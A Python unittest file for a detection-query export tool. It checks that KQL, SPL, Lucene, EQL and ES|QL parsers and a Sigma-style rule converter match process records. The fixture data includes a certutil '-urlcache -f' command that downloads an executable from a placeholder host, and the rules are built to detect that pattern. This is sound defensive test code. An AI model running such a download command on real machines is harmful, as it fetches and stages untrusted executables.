"""Run: uv run python -m unittest discover -s tests -v   (from harness/export)"""
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from mithexport import parsers
from mithexport.qast import Table, evaluate, mask_ids
from mithexport.schemas import selftest
from mithexport.targets import TARGETS, convert

ROWS = [{"CommandLine": "certutil -urlcache -f http://x/a.exe", "Image": "C:\\Windows\\System32\\certutil.exe"},
        {"CommandLine": "notepad.exe", "Image": "C:\\Windows\\notepad.exe"}]


def run(parse, q, rows=ROWS, mode="strict", d="x"):
    ast = parse(q)
    ast = ast[0] if isinstance(ast, tuple) and len(ast) == 2 and isinstance(ast[1], list) and ast[0] not in ("and", "or", "not", "leaf") else ast
    return mask_ids(evaluate(ast, Table(rows), mode, d), [0, 1])


class Parsers(unittest.TestCase):
    def test_kql(self):
        self.assertEqual(run(parsers.parse_kql, 'T\n| where CommandLine contains "URLCACHE" and Image endswith "\\\\certutil.exe"'), [0])
        self.assertEqual(run(parsers.parse_kql, 'T\n| where not(CommandLine contains "urlcache")'), [1])
        self.assertEqual(run(parsers.parse_kql, 'T\n| where CommandLine == "NOTEPAD.EXE"'), [])  # == is case-sensitive
        self.assertEqual(run(parsers.parse_kql, 'T\n| where CommandLine =~ "NOTEPAD.EXE"'), [1])

    def test_spl_precedence_or_before_and(self):
        q = 'source="s" CommandLine="*urlcache*" OR CommandLine="*zzz*" Image="*\\\\certutil.exe"'
        rows = [{"CommandLine": "urlcache", "Image": "C:\\x\\certutil.exe", "source": "s"}, {"CommandLine": "urlcache", "Image": "a", "source": "s"}]
        ast, _ = parsers.parse_spl(q)
        self.assertEqual(mask_ids(evaluate(ast, Table(rows), "strict", "spl"), [0, 1]), [0])

    def test_lucene(self):
        self.assertEqual(run(parsers.parse_lucene, "CommandLine:*urlcache* AND (NOT CommandLine:*zzz*)"), [0])
        self.assertEqual(run(parsers.parse_lucene, "CommandLine:(*urlcache* OR notepad.exe)"), [0, 1])

    def test_esql_unknown_escape_is_reported(self):
        with self.assertRaises(parsers.Unsupported):
            parsers.parse_esql('from * metadata _id | where a like "*\\*x"')

    def test_eql_and_esql(self):
        self.assertEqual(run(parsers.parse_eql, 'any where CommandLine like~ ("*URLCACHE*", "zz")'), [0])
        self.assertEqual(run(parsers.parse_esql, 'from * metadata _id | where CommandLine like "*urlcache*"'), [0])


class Pipelines(unittest.TestCase):
    rule = {"title": "t", "logsource": {"category": "process_creation", "product": "windows"},
            "detection": {"s": {"Image|endswith": "\\certutil.exe", "CommandLine|contains": "urlcache"}, "condition": "s"}}

    def test_every_target_converts_a_simple_rule(self):
        for t in TARGETS:
            q, err = convert(self.rule, t)
            self.assertIsNone(err, t)
            self.assertIn("urlcache", q)

    def test_field_table_matches_pipelines(self):
        self.assertEqual(selftest(), [])


if __name__ == "__main__":
    unittest.main()
